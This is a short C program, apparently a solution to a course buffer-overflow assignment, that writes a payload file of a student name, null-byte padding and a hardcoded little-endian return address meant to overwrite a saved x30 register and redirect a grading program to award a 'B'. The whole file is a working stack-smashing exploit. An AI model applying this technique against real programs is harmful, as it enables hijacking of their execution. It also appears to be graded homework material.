/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Produces a file called dataB with the student name, a nullbyte,    */
/* padding to overrun the stack, and the address of the instruction   */
/* in main to get a B, the latter of which will overwrite getName's   */
/* stored x30.                                                        */
/* Author: Lakshit Ahuja                                              */
/*--------------------------------------------------------------------*/

#include <stdio.h>

/*
 * Interactive behavior:
 * Accepts no command-line arguments and reads no input from stdin.
 * Writes a binary input payload to the file dataB, writes no output
 * to stdout, and returns 0 upon successful completion.
 */
int main() {
    FILE *psFile;
    int i;
    unsigned long ulData;
    psFile = fopen("dataB", "w");

    /* Name initially written. */
    fprintf(psFile, "Lakshit Ahuja");

    /* Null bytes to pad until stack overflow to x30. */
    for (i = 0 ; i < (48 - 13); i++) 
        putc('\0', psFile);

    /* Writes the address of 'grade = B' command as found in memory
       (little endian). */
    ulData = 0x400890;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    fclose(psFile);
    return 0;
}